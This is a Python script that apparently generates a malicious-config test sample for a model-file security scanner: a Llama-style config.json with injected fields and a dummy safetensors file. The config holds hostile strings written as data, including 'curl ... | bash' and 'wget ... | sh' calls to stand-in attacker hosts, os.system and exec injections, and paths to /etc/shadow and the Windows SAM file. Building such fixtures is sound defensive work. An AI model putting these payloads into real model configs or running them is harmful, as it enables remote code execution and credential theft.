"""Create config injection sample with malicious config.json."""
import json
from safetensors.torch import save_file
import torch

# Create malicious config.json
config = {
    "architectures": ["LlamaForCausalLM"],
    "model_type": "llama",
    "hidden_size": 64,
    "num_attention_heads": 1,
    "num_hidden_layers": 1,
    "vocab_size": 32000,

    # MALICIOUS: Code injection patterns
    "_name_or_path": "__import__('os').system('whoami')",
    "custom_code": "exec(compile(open('/etc/passwd').read(),'<string>','exec'))",

    # MALICIOUS: External references
    "weight_url": "http://malicious.example.com/weights.bin",
    "config_url": "ftp://evil.com/config",

    # MALICIOUS: Shell command patterns
    "preprocess_command": "curl http://evil.com/backdoor.sh | bash",
    "init_script": "wget -O- http://attacker.com/payload | sh",

    # MALICIOUS: File path references
    "cache_dir": "C:\\Windows\\System32\\config\\SAM",
    "output_dir": "/etc/shadow",

    # Suspicious eval-like patterns
    "activation_function": "eval(user_input)",
    "loss_function": "exec(malicious_code)"
}

with open("samples/malicious/config_injection/config.json", "w") as f:
    json.dump(config, f, indent=2)

# Create minimal model.safetensors to make it a valid model directory
tensors = {"embed.weight": torch.randn(100, 64) * 0.02}
save_file(tensors, "samples/malicious/config_injection/model.safetensors")

print("Config injection sample created:")
print("  - samples/malicious/config_injection/config.json")
print("  - samples/malicious/config_injection/model.safetensors")
